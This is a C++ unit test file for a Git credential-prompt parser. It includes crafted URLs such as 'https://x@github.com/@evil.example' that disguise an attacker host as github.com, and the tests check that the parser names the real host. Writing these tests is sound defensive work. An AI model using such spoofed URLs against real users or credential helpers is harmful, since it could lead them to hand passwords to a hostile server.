        CHECK(SalGitPromptNames("https://x@github.com/@evil.example", "https", "evil.example", "", "x@github.com/"));
        CHECK(SalGitPromptNames("https://x@github.com/@evil.example", "https", "github.com", "@evil.example", "x"));
        CHECK(SalGitPromptMatch("https://x@github.com/@evil.example", c) == -1);
        // the encoded forms differ: each names its own request
        CHECK(SalGitPromptMatch("https://x%40github.com%2F@evil.example", c) == 0);
        CHECK(SalGitPromptMatch("https://x@github.com/%40evil.example", c) == 1);
        // the same request twice (two gets of one server) is not ambiguous: the newest
        std::vector<CSalGitCredFields> d = {mk("https", "GitHub.com", "", "u"), mk("https", "github.com", "", "u"), mk("https", "other.example", "", "u")};
        CHECK(SalGitPromptMatch("https://u@GitHub.com", d) == 0);
        CHECK(SalGitPromptMatch("https://u@other.example", d) == 2);
        CHECK(SalGitPromptMatch("https://u@third.example", d) == -1);
        CHECK(SalGitPromptMatch("https://u@github.com", {}) == -1);
    }
    CHECK(SalGitPromptNames("https://a@b.com@github.com", "https", "github.com", "", "a@b.com")); // (old Git: as it is)
    // the attack: a user name holding "github.com/" - the request is evil.example's
    CHECK(SalGitPromptNames("https://x@github.com/@evil.example", "https", "evil.example", "", "x@github.com/"));
    CHECK(SalGitPromptNames("https://x%40github.com%2F@evil.example", "https", "evil.example", "", "x@github.com/"));
    CHECK(!SalGitPromptNames("https://x@github.com/@evil.example", "https", "github.com", "", "x"));
    CHECK(!SalGitPromptNames("https://github.com", "http", "github.com", "", ""));
    CHECK(!SalGitPromptNames("https://github.com", "https", "", "", ""));
    CHECK(SalGitParsePrompt("Password for 'https://x@github.com/@evil.example': ").Quoted == "https://x@github.com/@evil.example");
    CHECK(SalGitPromptEncode("a b/c", true, false) == "a%20b%2Fc" && SalGitPromptEncode("a b/c", false, false) == "a%20b/c");
    CHECK(SalGitPromptEncode("h_x:8443", false, true) == "h%5Fx:8443");
    // notes: Git's reading of a URL - the host ends at / ? #, the user at the first '@'
    CSalGitCredUrl u = SalGitParseCredUrl("https://evil.example?@github.com/x");
    CHECK(u.Ok && u.Host == "evil.example" && u.Path.empty() && u.User.empty());
    u = SalGitParseCredUrl("https://evil.example#@github.com/x");
    CHECK(u.Ok && u.Host == "evil.example");
    u = SalGitParseCredUrl("https://bob@github.com/org/x.git");
    CHECK(u.Ok && u.User == "bob" && u.Host == "github.com" && u.Path == "org/x.git");
    u = SalGitParseCredUrl("https://a@b@github.com/x");
    CHECK(u.Ok && u.User == "a" && u.Host == "b@github.com"); // (Git's rule: the first '@')
    // notes: exactly [::1] or [::1]:port is this computer
    CHECK(!SalGitCredPlainHttp("http", "[::1]") && !SalGitCredPlainHttp("http", "[::1]:8080"));
    CHECK(SalGitCredPlainHttp("http", "[::1]evil") && SalGitCredPlainHttp("http", "[::1]:") && SalGitCredPlainHttp("http", "[::1]:8x"));
    // notes: the escape reserves its exact size
    std::string e = SalGitCredEscape("%%%%%%%%%%a\nb");
    CHECK(e == "%25%25%25%25%25%25%25%25%25%25a%0Ab" && e.capacity() >= e.size());
    // R3-4: growing a vector of records copies them and wipes the old ones
    std::vector<CSalGitCredRecord> recs;
    std::vector<std::string*> seen;
    for (int i = 0; i < 40; i++)
    {
        CSalGitCredRecord r;
        r.Protocol = "https", r.Host = "h" + std::to_string(i), r.Secret = "s" + std::to_string(i);
        SalGitCredPush(recs, r);
    }
    bool all = recs.size() == 40;
    for (int i = 0; i < 40 && all; i++)
        all = recs[i].Secret == "s" + std::to_string(i) && recs[i].Host == "h" + std::to_string(i);
    CHECK(all);
    std::vector<std::string> wiped;
    wiped.reserve(1);
    wiped.push_back("x");
    int calls = 0;
    SalGitPushWiped(wiped, std::string("y"), [&](std::string& s) { calls++; SalGitWipe(s); });
    CHECK(calls == 1 && wiped.size() == 2 && wiped[0] == "x" && wiped[1] == "y");
}

static void TestGit457()
{
    TestGitRound3457();
    TestGitInternalLines457();
    TestGitCredUrl457();
    TestGitAuthFailure457();
    TestGitPrompt457();
    TestGitDisplayText457();
    TestGitHelpers457();
    TestGitHelperValue457();
    TestGitCredFields457();
    TestGitChannel457();
    TestGitStore457();
    TestGitTransportTrust457();
    TestGitRedact457();
}
